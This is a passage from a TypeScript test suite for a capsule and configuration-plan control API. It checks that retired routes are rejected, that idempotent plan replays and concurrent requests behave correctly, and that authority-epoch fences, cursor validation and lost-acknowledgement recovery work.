  const adoptedTarget = await fixture.operations.capsules.getInstallConfig(
    adopted.installConfigReAdoption.targetInstallConfigId,
  );
  const receipt = adoptedTarget.internal?.reAdoption;
  if (!receipt || !adoptedTarget.internal) {
    throw new Error("re-adoption target receipt is missing");
  }
  const {
    derivedTargetDigest: _derivedTargetDigest,
    ...receiptCore
  } = receipt;
  const {
    reAdoption: _reAdoption,
    repositoryInstallUxDigest: _repositoryInstallUxDigest,
    sourceSnapshotId: _sourceSnapshotId,
    ...unmarkedInternal
  } = adoptedTarget.internal;
  const target = await sealInstallConfigSuccessor({
    target: { ...adoptedTarget, internal: unmarkedInternal },
    receiptCore,
  });
  expect(await hasValidDerivedTargetSeal(target)).toBe(true);
  await fixture.deployStore.putInstallConfig(target);
  expect(target.internal?.reAdoption).toBeDefined();
  expect(
    target.internal?.genericOpenTofuVariableContractDigest,
  ).toBeUndefined();
  const [beforeDigest, beforeEpoch] = await Promise.all([
    stableJsonDigest(target),
    fixture.operations.capsules.getCapsuleExecutionAuthorityEpoch(
      fixture.seeded.capsule.id,
    ),
  ]);

  const rejected = await controlJson<{
    readonly error: {
      readonly code: string;
      readonly details?: { readonly reason?: string };
    };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "PATCH",
      path: `/api/v1/capsule-configs/${target.id}`,
      body: {
        variableMapping: {
          public_url: "https://bypassed-readoption.takosumi.test",
        },
      },
    },
    405,
  );
  expect(rejected.error).toMatchObject({
    code: "method_not_allowed",
  });
  expect(
    await stableJsonDigest(
      await fixture.operations.capsules.getInstallConfig(target.id),
    ),
  ).toBe(beforeDigest);
  expect(
    await fixture.operations.capsules.getCapsuleExecutionAuthorityEpoch(
      fixture.seeded.capsule.id,
    ),
  ).toBe(beforeEpoch);
});

test("retired ProviderBindings PUT cannot replace reviewed configuration-plan authority", async () => {
  const { fixture, path, body } = await configurationPlanRouteFixture(
    "configuration-binding-authority",
  );
  const planned = await controlJson<CapsuleConfigurationPlanResponse>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "configuration-binding-authority-v1" },
      body,
    },
    201,
  );
  const currentConfig = await fixture.operations.capsules.getInstallConfig(
    planned.configurationPlan.targetInstallConfigId,
  );
  expect(currentConfig.internal?.reAdoption).toBeDefined();
  const beforeBindingSet = await fixture.operations.capsules
    .getProviderBindingSetByCapsule(
      fixture.seeded.capsule.id,
      fixture.seeded.capsule.environment,
    );
  if (!beforeBindingSet) {
    throw new Error("configuration Plan did not retain ProviderBinding authority");
  }
  const [beforeBindingDigest, beforeEpoch] = await Promise.all([
    stableJsonDigest(beforeBindingSet),
    fixture.operations.capsules.getCapsuleExecutionAuthorityEpoch(
      fixture.seeded.capsule.id,
    ),
  ]);

  const rejected = await controlJson<{
    readonly error: {
      readonly code: string;
      readonly details?: { readonly reason?: string };
    };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "PUT",
      path: `/api/v1/capsules/${fixture.seeded.capsule.id}/provider-bindings`,
      body: { bindings: [] },
    },
    405,
  );
  expect(rejected.error).toMatchObject({
    code: "method_not_allowed",
  });
  const afterBindingSet = await fixture.operations.capsules
    .getProviderBindingSetByCapsule(
      fixture.seeded.capsule.id,
      fixture.seeded.capsule.environment,
    );
  expect(afterBindingSet).toBeDefined();
  expect(await stableJsonDigest(afterBindingSet!)).toBe(beforeBindingDigest);
  expect(
    await fixture.operations.capsules.getCapsuleExecutionAuthorityEpoch(
      fixture.seeded.capsule.id,
    ),
  ).toBe(beforeEpoch);
});

test("configuration Plan replay never rebinds an immutable target after later configuration or state advancement", async () => {
  const {
    fixture,
    path,
    body: configurationBody,
  } = await configurationPlanRouteFixture(
    "configuration-plan-late-replay",
  );
  const firstGuard = await readReAdoptionGuard(fixture);
  const firstBody = {
    ...configurationBody,
    variablePatch: {
      set: { public_url: "https://late-replay-first.takosumi.test" },
      remove: [],
    },
    expected: { authorityGuard: firstGuard },
  };
  const first = await controlJson<CapsuleConfigurationPlanResponse>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "configuration-plan-late-first-v1" },
      body: firstBody,
    },
    201,
  );

  const secondGuard = await readReAdoptionGuard(fixture);
  const second = await controlJson<CapsuleConfigurationPlanResponse>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "configuration-plan-late-second-v1" },
      body: {
        ...firstBody,
        variablePatch: {
          set: { public_url: "https://late-replay-second.takosumi.test" },
          remove: [],
        },
        expected: { authorityGuard: secondGuard },
      },
    },
    201,
  );
  expect(second.capsule.installConfigId).toBe(
    second.configurationPlan.targetInstallConfigId,
  );
  expect(second.configurationPlan.targetInstallConfigId).not.toBe(
    first.configurationPlan.targetInstallConfigId,
  );

  // Simulate an Apply advancing state after the later successor. The original
  // Plan remains the only durable completion receipt for the first key.
  const advanced = await fixture.operations.capsules.getCapsule(
    fixture.seeded.capsule.id,
  );
  await fixture.deployStore.putCapsule({
    ...advanced,
    currentStateGeneration: advanced.currentStateGeneration + 1,
    status: "active",
    updatedAt: "2026-08-26T00:00:00.000Z",
  });

  const replay = await controlJson<CapsuleConfigurationPlanResponse>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "configuration-plan-late-first-v1" },
      body: firstBody,
    },
    200,
  );
  expect(replay.configurationPlan.replayed).toBe(true);
  expect(replay.configurationPlan.planRunId).toBe(
    first.configurationPlan.planRunId,
  );
  expect(replay.capsule.installConfigId).toBe(
    second.configurationPlan.targetInstallConfigId,
  );
  expect(
    (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
      (run) => run.type === "plan",
    ),
  ).toHaveLength(2);
});

test("Workspace Run route serves opaque keyset pages and rejects malformed cursors", async () => {
  const fixture = await reAdoptionRouteFixture("runs-keyset-route");
  const workspaceId = fixture.seeded.workspace.id;
  for (const [id, createdAt] of [
    ["run_route_new", "2030-01-02T00:00:00.000Z"],
    ["run_route_tie_b", "1893456000000"],
    ["run_route_tie_a", "1893456000000"],
  ] as const) {
    await fixture.deployStore.putCompatibilityCheckRun({
      id,
      workspaceId,
      type: "compatibility_check",
      status: "succeeded",
      createdBy: "test",
      createdAt,
    });
  }

  const first = await controlJson<{
    readonly runs: readonly { readonly id: string }[];
    readonly nextCursor?: string;
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "GET",
      path: `/api/v1/workspaces/${workspaceId}/runs?limit=2`,
    },
    200,
  );
  expect(first.runs.map(({ id }) => id)).toEqual([
    "run_route_new",
    "run_route_tie_b",
  ]);
  expect(first.nextCursor).toBeString();

  await fixture.deployStore.putCompatibilityCheckRun({
    id: "run_route_inserted",
    workspaceId,
    type: "compatibility_check",
    status: "succeeded",
    createdBy: "test",
    createdAt: "2031-01-01T00:00:00.000Z",
  });
  const second = await controlJson<{
    readonly runs: readonly { readonly id: string }[];
    readonly nextCursor?: string;
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "GET",
      path: `/api/v1/workspaces/${workspaceId}/runs?limit=2&cursor=${encodeURIComponent(first.nextCursor!)}`,
    },
    200,
  );
  expect(second.runs.map(({ id }) => id)).toEqual(["run_route_tie_a"]);
  expect(second.nextCursor).toBeUndefined();

  const malformed = await controlJson<{ readonly error: { readonly code: string } }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "GET",
      path: `/api/v1/workspaces/${workspaceId}/runs?cursor=not-a-cursor`,
    },
    400,
  );
  expect(malformed.error.code).toBe("invalid_argument");

  const oversized = await controlJson<{
    readonly error: { readonly code: string };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "GET",
      path: `/api/v1/workspaces/${workspaceId}/runs?cursor=${"a".repeat(2049)}`,
    },
    400,
  );
  expect(oversized.error.code).toBe("invalid_argument");
});

test("concurrent identical configuration Plan requests share one durable PlanRun", async () => {
  const barrier = () => {
    let release!: () => void;
    const reached = new Promise<void>((resolve) => { release = resolve; });
    return { reached, release };
  };
  for (const schedule of ["before-canonical-commit", "after-canonical-commit"] as const) {
    const { fixture, path, body } = await configurationPlanRouteFixture(
      `configuration-plan-concurrent-${schedule}`,
    );
    const readPlan = fixture.deployStore.getPlanRun.bind(fixture.deployStore);
    const preparePlan = fixture.deployStore.preparePlanRun.bind(fixture.deployStore);
    const bothAbsent = barrier();
    const committed = barrier();
    const acknowledge = barrier();
    const absentObservations: string[] = [];
    let committedPlanId: string | undefined;
    if (schedule === "before-canonical-commit") {
      fixture.deployStore.getPlanRun = async (id) => {
        const observed = await readPlan(id);
        if (absentObservations.length < 2) {
          expect(observed).toBeUndefined();
          absentObservations.push(id);
          if (absentObservations.length === 2) bothAbsent.release();
          await bothAbsent.reached;
        }
        return observed;
      };
    } else {
      fixture.deployStore.preparePlanRun = async (input) => {
        const prepared = await preparePlan(input);
        if (prepared.status === "created") {
          committedPlanId = prepared.run.id;
          committed.release();
          // The real row/inputs exist while the first request still awaits ACK.
          await acknowledge.reached;
        }
        return prepared;
      };
    }
    const call = async () => {
      const built = request("POST", path, {
        cookie: fixture.cookie,
        headers: { "idempotency-key": "configuration-plan-concurrent-v1" },
        body,
      });
      const response = await handleControlRoute({
        request: built.request,
        url: built.url,
        store: fixture.accountStore,
        operations: fixture.operations,
      });
      expect(response).toBeDefined();
      expect(response!.headers.get("server-timing")).toContain(
        "tk_control_dispatch",
      );
      return {
        status: response!.status,
        body: (await response!.json()) as CapsuleConfigurationPlanResponse,
      };
    };
    const pending: ReturnType<typeof call>[] = [];
    try {
      let results: Awaited<ReturnType<typeof call>>[];
      if (schedule === "before-canonical-commit") {
        pending.push(
          call().finally(bothAbsent.release),
          call().finally(bothAbsent.release),
        );
        results = await Promise.all(pending);
      } else {
        let firstReturned = false;
        const first = call().then((result) => {
          firstReturned = true;
          return result;
        });
        pending.push(first);
        await Promise.race([
          committed.reached,
          first.then(() => { throw new Error("First request skipped the canonical commit barrier"); }),
        ]);
        expect(committedPlanId).toBeDefined();
        expect((await readPlan(committedPlanId!))?.id).toBe(committedPlanId);
        const second = call();
        pending.push(second);
        const replay = await second;
        expect(firstReturned).toBe(false);
        acknowledge.release();
        results = [await first, replay];
      }
      expect(results.map((result) => [
        result.status,
        result.body.configurationPlan.replayed,
      ])).toEqual(schedule === "before-canonical-commit"
        ? [[201, false], [201, false]]
        : [[201, false], [200, true]]);
      const firstPlan = results[0].body.configurationPlan;
      for (const result of results) {
        expect(result.body.configurationPlan).toEqual({
          ...firstPlan,
          replayed: result.body.configurationPlan.replayed,
        });
        expect(result.body.capsule.id).toBe(fixture.seeded.capsule.id);
        expect(result.body.capsule.installConfigId).toBe(firstPlan.targetInstallConfigId);
        expect(result.body.links.run).toBe(`/api/v1/runs/${firstPlan.planRunId}`);
      }
      if (schedule === "before-canonical-commit") {
        expect(absentObservations).toEqual([firstPlan.planRunId, firstPlan.planRunId]);
      } else {
        expect(committedPlanId).toBe(firstPlan.planRunId);
      }
      expect(new Set(results.map((result) => result.body.configurationPlan.planRunId)))
        .toHaveLength(1);
      const plans = (await fixture.operations.listRuns(fixture.seeded.workspace.id))
        .filter((run) => run.type === "plan");
      expect(plans).toHaveLength(1);
      expect(plans[0].id).toBe(firstPlan.planRunId);
      const events = await fixture.deployStore.listActivityEvents(fixture.seeded.workspace.id);
      expect(events.filter((event) => event.action === "run.plan_created")).toHaveLength(1);
      expect(events.filter((event) => event.action === "capsule.install_config_rebound"))
        .toHaveLength(1);
    } finally {
      // A rejection cannot leave the other owned request at a test barrier.
      bothAbsent.release();
      acknowledge.release();
      await Promise.allSettled(pending);
      fixture.deployStore.getPlanRun = readPlan;
      fixture.deployStore.preparePlanRun = preparePlan;
    }
  }
});

test("owned Capsule configuration Plan records its authenticated creator and replays exact evidence", async () => {
  const { fixture, path, body } = await configurationPlanRouteFixture(
    "configuration-plan-owned-actor",
    { owned: true },
  );
  const first = await controlJson<CapsuleConfigurationPlanResponse>({
    operations: fixture.operations,
    store: fixture.accountStore,
    cookie: fixture.cookie,
    method: "POST",
    path,
    headers: { "idempotency-key": "owned-configuration-plan" },
    body,
  }, 201);
  const plan = await fixture.operations.getRun(first.configurationPlan.planRunId);
  expect(plan).toMatchObject({
    capsuleId: fixture.seeded.capsule.id,
    createdBy: "user_test",
  });
  expect(await fixture.deployStore.getPlanRun(plan.id)).toMatchObject({
    ownershipEpoch: 0,
    createdBy: "user_test",
  });
  const compatibilityRun = (await fixture.operations.listRuns(fixture.seeded.workspace.id))
    .find((run) => run.id.startsWith("ccr_"));
  expect(compatibilityRun?.createdBy).toMatch(/^capsule-configuration-plan:/u);

  const replay = await controlJson<CapsuleConfigurationPlanResponse>({
    operations: fixture.operations,
    store: fixture.accountStore,
    cookie: fixture.cookie,
    method: "POST",
    path,
    headers: { "idempotency-key": "owned-configuration-plan" },
    body,
  }, 200);
  expect(replay.configurationPlan.planRunId).toBe(plan.id);
  expect(replay.configurationPlan.replayed).toBe(true);
});

test("configuration Plan authority fence aborts a target-current interleaving before Run persistence", async () => {
  const { fixture, path, body } = await configurationPlanRouteFixture(
    "configuration-plan-atomic-fence",
  );
  const original = fixture.deployStore.preparePlanRun.bind(
    fixture.deployStore,
  );
  const store = fixture.deployStore as unknown as {
    preparePlanRun: typeof fixture.deployStore.preparePlanRun;
  };
  let interleaved = false;
  store.preparePlanRun = async (input) => {
    if (!interleaved && input.expectedCapsulePlanAuthority !== undefined) {
      interleaved = true;
      const current = await fixture.deployStore.getCapsule(
        fixture.seeded.capsule.id,
      );
      if (!current) throw new Error("fixture Capsule disappeared");
      // Rebind has already made the sealed target current by this point. A
      // destroy/restore transition advances the durable authority epoch while
      // preserving the target, modelling a later successor/re-adoption race
      // immediately before the Core store's Run insert.
      await fixture.deployStore.putCapsule({
        ...current,
        status: "destroyed",
        updatedAt: "2026-08-26T00:00:00.001Z",
      });
      await fixture.deployStore.putCapsule({
        ...current,
        status: "active",
        updatedAt: "2026-08-26T00:00:00.002Z",
      });
    }
    return await original(input);
  };
  try {
    const rejected = await controlJson<{
      readonly error: {
        readonly code: string;
        readonly details?: { readonly reason?: string };
      };
    }>(
      {
        operations: fixture.operations,
        store: fixture.accountStore,
        cookie: fixture.cookie,
        method: "POST",
        path,
        headers: { "idempotency-key": "configuration-plan-atomic-fence-v1" },
        body,
      },
      409,
    );
    expect(rejected.error).toMatchObject({
      code: "failed_precondition",
      details: { reason: "capsule_configuration_identity_conflict" },
    });
  } finally {
    store.preparePlanRun = original;
  }

  expect(interleaved).toBe(true);
  expect(
    (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
      (run) => run.type === "plan",
    ),
  ).toHaveLength(0);
  const current = await fixture.deployStore.getCapsule(
    fixture.seeded.capsule.id,
  );
  expect(current?.installConfigId).toBe(
    (await fixture.operations.capsules.getCapsule(fixture.seeded.capsule.id))
      .installConfigId,
  );
  expect(
    await fixture.deployStore.getCapsuleExecutionAuthorityEpoch(
      fixture.seeded.capsule.id,
    ),
  ).toBe(4);

  // The now-advanced target cannot poison a replay into minting a stale Plan.
  const replayRejected = await controlJson<{
    readonly error: {
      readonly code: string;
      readonly details?: { readonly reason?: string };
    };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "configuration-plan-atomic-fence-v1" },
      body,
    },
    409,
  );
  expect(replayRejected.error).toMatchObject({
    code: "failed_precondition",
    details: { reason: "capsule_configuration_identity_conflict" },
  });
  expect(
    (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
      (run) => run.type === "plan",
    ),
  ).toHaveLength(0);
});

test("Capsule Plan facade retains the earlier Workspace management epoch", async () => {
  const { fixture } = await configurationPlanRouteFixture(
    "configuration-plan-retained-management",
  );
  await expect(fixture.operations.createCapsulePlan(fixture.seeded.capsule.id, {
    expectedWorkspaceManagementAuthority: {
      workspaceId: fixture.seeded.workspace.id,
      managementState: "active",
      managementEpoch: 2,
    },
  })).rejects.toMatchObject({
    code: "failed_precondition",
    details: { reason: "workspace_management_admission_conflict" },
  });
  expect(
    (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
      (run) => run.type === "plan",
    ),
  ).toHaveLength(0);
});

test("an un-applied repository install cannot replace its reviewed SourceSnapshot through the Plan facade", async () => {
  const fixture = await reAdoptionRouteFixture("initial-revision-pin", {
    genericDefault: true,
  });
  const { capsule, installConfig, snapshot } = fixture.seeded;
  await fixture.deployStore.putInstallConfig({
    ...installConfig,
    installExperience: {
      ...installConfig.installExperience,
      repositoryInstallUx: { status: "accepted" },
    },
  });
  const revisedSnapshotId = "snap_initial_revision_pin_revised";
  await fixture.deployStore.putSourceSnapshot({
    ...snapshot,
    id: revisedSnapshotId,
    resolvedCommit: "a".repeat(40),
  });

  await expect(fixture.operations.createCapsulePlan(capsule.id, {
    sourceSnapshotId: revisedSnapshotId,
    planRunId: "plan_initial_revision_pin",
    actor: "git-revision-plan:grp_initial_revision_pin",
  })).rejects.toMatchObject({
    code: "failed_precondition",
    details: { reason: "repository_install_ux_snapshot_mismatch" },
  });
  expect((await fixture.operations.listRuns(capsule.workspaceId)).filter(
    (run) => run.type === "plan",
  )).toHaveLength(0);
});

test("configuration Plan cannot move existing successor authority after Workspace drain", async () => {
  const { fixture, path, body } = await configurationPlanRouteFixture(
    "configuration-plan-drain-before-rebind",
  );
  const before = await configurationAuthoritySnapshot(fixture);
  const original = fixture.operations.capsules.rebindInstallConfig.bind(
    fixture.operations.capsules,
  );
  let drained = false;
  fixture.operations.capsules.rebindInstallConfig = async (...args) => {
    const stopped = await fixture.deployStore.beginWorkspaceDraining(
      fixture.seeded.workspace.id,
      {
        workspaceId: fixture.seeded.workspace.id,
        managementState: "active",
        managementEpoch: 1,
      },
    );
    expect(stopped.status).toBe("started");
    drained = true;
    return await original(...args);
  };
  try {
    await controlJson(
      {
        operations: fixture.operations,
        store: fixture.accountStore,
        cookie: fixture.cookie,
        method: "POST",
        path,
        headers: { "idempotency-key": "configuration-plan-drain-before-rebind-v1" },
        body,
      },
      409,
    );
  } finally {
    fixture.operations.capsules.rebindInstallConfig = original;
  }
  expect(drained).toBe(true);
  expect(await configurationAuthoritySnapshot(fixture)).toEqual(before);
  expect(
    (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
      (run) => run.type === "plan",
    ),
  ).toHaveLength(0);
  // The target row exists, but a retry must not finish new authority work.
  await controlJson(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "configuration-plan-drain-before-rebind-v1" },
      body,
    },
    409,
  );
  expect(await configurationAuthoritySnapshot(fixture)).toEqual(before);
});

test("configuration Plan recovers a lost acknowledgement at target creation", async () => {
  const { fixture, path, body } = await configurationPlanRouteFixture(
    "configuration-plan-lost-target",
  );
  const capsules = fixture.operations.capsules as unknown as {
    createInstallConfigIfAbsent: typeof fixture.operations.capsules.createInstallConfigIfAbsent;
  };
  const original = capsules.createInstallConfigIfAbsent.bind(
    fixture.operations.capsules,
  );
  let loseAck = true;
  capsules.createInstallConfigIfAbsent = async (...args) => {
    const created = await original(...args);
    if (loseAck) {
      loseAck = false;
      throw new OpenTofuControllerError(
        "failed_precondition",
        "simulated target persistence acknowledgement loss",
      );
    }
    return created;
  };
  try {
    await controlJson(
      {
        operations: fixture.operations,
        store: fixture.accountStore,
        cookie: fixture.cookie,
        method: "POST",
        path,
        headers: { "idempotency-key": "configuration-plan-lost-target-v1" },
        body,
      },
      409,
    );
  } finally {
    capsules.createInstallConfigIfAbsent = original;
  }
  const recovered = await controlJson<CapsuleConfigurationPlanResponse>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "configuration-plan-lost-target-v1" },
      body,
    },
    201,
  );
  expect(recovered.configurationPlan.replayed).toBe(false);
  expect(
    (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
      (run) => run.type === "plan",
    ),
  ).toHaveLength(1);
});

test("configuration Plan does not rebind a persisted target after a resumed Workspace epoch", async () => {
  const { database, fixture: routeFixture } = await d1ConfigurationPlanRouteFixture(
    "configuration-plan-lost-target-management-epoch",
  );
  const { fixture, path, body } = routeFixture;
  const before = await configurationAuthoritySnapshot(fixture);
  const capsules = fixture.operations.capsules as unknown as {
    createInstallConfigIfAbsent: typeof fixture.operations.capsules.createInstallConfigIfAbsent;
  };
  const original = capsules.createInstallConfigIfAbsent.bind(
    fixture.operations.capsules,
  );
  let loseAck = true;
  capsules.createInstallConfigIfAbsent = async (...args) => {
    const created = await original(...args);
    if (loseAck) {
      loseAck = false;
      throw new OpenTofuControllerError(
        "failed_precondition",
        "simulated target persistence acknowledgement loss before rebind",
      );
    }
    return created;
  };
  try {
    await controlJson(
      {
        operations: fixture.operations,
        store: fixture.accountStore,
        cookie: fixture.cookie,
        method: "POST",
        path,
        headers: { "idempotency-key": "configuration-plan-lost-target-management-epoch-v1" },
        body,
      },
      409,
    );
  } finally {
    capsules.createInstallConfigIfAbsent = original;
  }
  expect(loseAck).toBe(false);
  expect(await configurationAuthoritySnapshot(fixture)).toEqual(before);
  expect(
    (
      await fixture.deployStore.listInstallConfigs(
        fixture.seeded.workspace.id,
      )
    ).filter(
      (config) => config.internal?.reAdoption?.capsuleId === fixture.seeded.capsule.id,
    ),
  ).toHaveLength(1);
  expect(
    (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
      (run) => run.type === "plan",
    ),
  ).toHaveLength(0);
  const planJobsBeforeRetry = fixture.runner.planJobs.length;

  await resumeD1WorkspaceAtEpoch3(database, fixture);

  const rejected = await controlJson<{
    readonly error: { readonly code: string };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "configuration-plan-lost-target-management-epoch-v1" },
      body,
    },
    409,
  );
  expect(rejected.error).toBeDefined();
  expect(await configurationAuthoritySnapshot(fixture)).toEqual(before);
  expect(
    (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
      (run) => run.type === "plan",
    ),
  ).toHaveLength(0);
  expect(fixture.runner.planJobs).toHaveLength(planJobsBeforeRetry);
});

test("configuration Plan revalidates provider semantics after a lost target acknowledgement", async () => {
  const { fixture, path, body } = await configurationPlanRouteFixture(
    "configuration-plan-lost-target-provider-revalidation",
  );
  const binding = body.providerBindings[0];
  if (!binding) throw new Error("fixture ProviderBinding is missing");
  const before = await configurationAuthoritySnapshot(fixture);
  const capsules = fixture.operations.capsules as unknown as {
    createInstallConfigIfAbsent: typeof fixture.operations.capsules.createInstallConfigIfAbsent;
  };
  const original = capsules.createInstallConfigIfAbsent.bind(
    fixture.operations.capsules,
  );
  let loseAck = true;
  capsules.createInstallConfigIfAbsent = async (...args) => {
    const created = await original(...args);
    if (loseAck) {
      loseAck = false;
      throw new OpenTofuControllerError(
        "failed_precondition",
        "simulated target persistence acknowledgement loss",
      );
    }
    return created;
  };
  try {
    await controlJson(
      {
        operations: fixture.operations,
        store: fixture.accountStore,
        cookie: fixture.cookie,
        method: "POST",
        path,
        headers: {
          "idempotency-key":
            "configuration-plan-lost-target-provider-revalidation-v1",
        },
        body,
      },
      409,
    );
  } finally {
    capsules.createInstallConfigIfAbsent = original;
  }
  expect(await configurationAuthoritySnapshot(fixture)).toEqual(before);

  const connection = await fixture.deployStore.getConnection(
    binding.connectionId,
  );
  if (!connection) throw new Error("fixture ProviderConnection is missing");
  await fixture.deployStore.putConnection({
    ...connection,
    status: "revoked",
    revokedAt: "2026-09-04T00:00:00.000Z",
    updatedAt: "2026-09-04T00:00:00.000Z",
  });

  const rejected = await controlJson<{
    readonly error: {
      readonly code: string;
      readonly details?: { readonly reason?: string };
    };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: {
        "idempotency-key":
          "configuration-plan-lost-target-provider-revalidation-v1",
      },
      body,
    },
    409,
  );
  expect(rejected.error).toMatchObject({
    code: "failed_precondition",
    details: { reason: "provider_connection_not_ready" },
  });
  expect(await configurationAuthoritySnapshot(fixture)).toEqual(before);
  expect(
    (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
      (run) => run.type === "plan",
    ),
  ).toEqual([]);
});

test("configuration Plan recovers after the atomic rebind acknowledgement is lost", async () => {
  const { fixture, path, body } = await configurationPlanRouteFixture(
    "configuration-plan-lost-rebind",
  );
  const capsules = fixture.operations.capsules as unknown as {
    rebindInstallConfig: typeof fixture.operations.capsules.rebindInstallConfig;
  };
  const original = capsules.rebindInstallConfig.bind(fixture.operations.capsules);
  let loseAck = true;
  capsules.rebindInstallConfig = async (...args) => {
    const rebound = await original(...args);
    if (loseAck) {
      loseAck = false;
      throw new OpenTofuControllerError(
        "failed_precondition",
        "simulated rebind acknowledgement loss",
      );
    }
    return rebound;
  };
  try {
    await controlJson(
      {
        operations: fixture.operations,
        store: fixture.accountStore,
        cookie: fixture.cookie,
        method: "POST",
        path,
        headers: { "idempotency-key": "configuration-plan-lost-rebind-v1" },
        body,
      },
      409,
    );
  } finally {
    capsules.rebindInstallConfig = original;
  }
  const recovered = await controlJson<CapsuleConfigurationPlanResponse>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "configuration-plan-lost-rebind-v1" },
      body,
    },
    201,
  );
  expect(recovered.configurationPlan.replayed).toBe(false);
  expect(
    (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
      (run) => run.type === "plan",
    ),
  ).toHaveLength(1);
});

test("a fresh session resumes the committed settings review without the original key or patch", async () => {
  const { fixture: { fixture, path, body: firstBody } } = await d1ConfigurationPlanRouteFixture(
    "configuration-plan-resume-from-current-target",
  );
  const original = fixture.operations.capsules.rebindInstallConfig.bind(fixture.operations.capsules);
  const capsulePath = path.slice(0, -"/configuration-plans".length);
  const session = {
    operations: fixture.operations,
    store: fixture.accountStore,
    cookie: fixture.cookie,
  };
  const prior = await controlJson<CapsuleConfigurationPlanResponse>({
    ...session, method: "POST", path,
    headers: { "idempotency-key": "configuration-plan-prior-review" },
    body: firstBody,
  }, 201);
  const body = { ...firstBody, expected: { authorityGuard: await readReAdoptionGuard(fixture) } };
  const readApp = () => controlJson<{
    readonly app: {
      readonly latestRun?: { readonly id: string };
      readonly progress: { readonly review?: { readonly runId: string } };
    };
  }>({ ...session, method: "GET", path: capsulePath + "/app" }, 200);
  expect((await readApp()).app.progress.review?.runId).toBe(prior.configurationPlan.planRunId);
  fixture.operations.capsules.rebindInstallConfig = async (...args) => {
    await original(...args);
    throw new OpenTofuControllerError("failed_precondition", "configuration request stopped after commit");
  };
  try {
    await controlJson({
      ...session,
      method: "POST",
      path,
      headers: { "idempotency-key": "configuration-plan-resume-from-current-target-v1" },
      body,
    }, 409);
  } finally {
    fixture.operations.capsules.rebindInstallConfig = original;
  }
  const rebound = await configurationAuthoritySnapshot(fixture);
  const planCount = async () => (await fixture.operations.listRuns(fixture.seeded.workspace.id))
    .filter((run) => run.type === "plan").length;
  expect(await planCount()).toBe(1);
  const { app } = await readApp();
  expect(app.latestRun?.id).toBe(prior.configurationPlan.planRunId);
  expect(app.progress.review).toBeUndefined();
  const getPlanRun = fixture.operations.getPlanRun;
  fixture.operations.getPlanRun = async (id) => {
    const response = await getPlanRun(id);
    if (id !== prior.configurationPlan.planRunId) return response;
    const { capsuleExecutionAuthorityEpoch: _legacyMissing, ...planRun } = response.planRun;
    return { ...response, planRun };
  };
  try {
    expect((await readApp()).app.progress.review).toBeUndefined();
  } finally {
    fixture.operations.getPlanRun = getPlanRun;
  }

  const now = Date.now();
  fixture.accountStore.saveAccountSession({
    sessionId: "settings-resume-new-session", subject: "user_test", createdAt: now, expiresAt: now + 60_000,
  });
  const freshSession = { ...session, cookie: `${ACCOUNT_SESSION_COOKIE_NAME}=settings-resume-new-session` };
  const context = await controlJson<{
    readonly capsule: { readonly installConfigId: string };
    readonly installConfigReAdoption: {
      readonly authorityGuard: string;
      readonly configurationPlanResumable?: true;
    };
  }>({ ...freshSession, method: "GET", path: capsulePath }, 200);
  const intent = {
    installConfigId: context.capsule.installConfigId,
    authorityGuard: context.installConfigReAdoption.authorityGuard,
  };
  expect(context.installConfigReAdoption.configurationPlanResumable).toBe(true);
  fixture.operations.getPlanRun = async () => { throw new Error("fixture Plan read unavailable"); };
  try {
    const withoutHint = await controlJson<typeof context>({ ...freshSession, method: "GET", path: capsulePath }, 200);
    expect(withoutHint.installConfigReAdoption).toEqual({ authorityGuard: intent.authorityGuard });
  } finally {
    fixture.operations.getPlanRun = getPlanRun;
  }
  const otherSubject = "settings-resume-other-admin";
  const otherSession = { ...session, cookie: seedSession(fixture.accountStore, otherSubject) };
  await fixture.deployStore.putWorkspaceMember({
    id: "settings-resume-other-member", workspaceId: fixture.seeded.workspace.id,
    accountId: otherSubject, roles: ["admin"], status: "active",
    createdAt: "2026-09-10T00:00:00.000Z", updatedAt: "2026-09-10T00:00:00.000Z",
  });
  const otherContext = await controlJson<typeof context>({ ...otherSession, method: "GET", path: capsulePath }, 200);
  expect(otherContext.installConfigReAdoption.configurationPlanResumable).toBeUndefined();
